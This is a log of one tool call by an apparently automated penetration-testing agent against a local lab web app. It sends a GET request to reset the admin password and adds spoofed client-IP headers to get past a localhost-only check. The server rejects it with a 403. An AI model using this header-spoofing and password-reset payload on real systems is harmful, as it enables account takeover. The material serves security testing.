# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Call ID**: 3ETXCkbnyJzTLhUsX3gS38AFx42

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: |-
    X-Forwarded-For: ::1
    X-Real-IP: ::1
    Forwarded: for="::1";host=localhost
    Client-IP: 127.0.0.1
    X-Client-IP: 127.0.0.1
    True-Client-IP: 127.0.0.1
https: auto
keyword: password
method: GET
query-params: username=admin&newpassword=AdminNewPass123!
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32834/reset_password
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32834/reset_password)
[info] request packet (378 bytes):
GET /reset_password?username=admin&newpassword=AdminNewPass123%21 HTTP/1.1
Host: 127.0.0.1:32834
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
X-Forwarded-For: ::1
X-Real-IP: ::1
Forwarded: for="::1";host=localhost
Client-IP: 127.0.0.1
X-Client-IP: 127.0.0.1
True-Client-IP: 127.0.0.1


[info] remote 127.0.0.1:32834 is open
[info] dns: 189ns, connect: 220.813µs, server: 4.063698ms, total: 15.238557ms
[info] response: HTTP/1.1 403 FORBIDDEN (body size: 12)
[info] request packet [size:378] saved to /home/djx/yakit-projects/temp/http-request-1299035756.txt
[info] response packet [size:192] saved to /home/djx/yakit-projects/temp/http-response-557959805.txt
[info] response packet (192 bytes):
HTTP/1.1 403 FORBIDDEN
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Sun, 31 May 2026 04:56:47 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 12

Unauthorized
[info] searching keyword pattern: password
``````````

## STDERR

(empty)
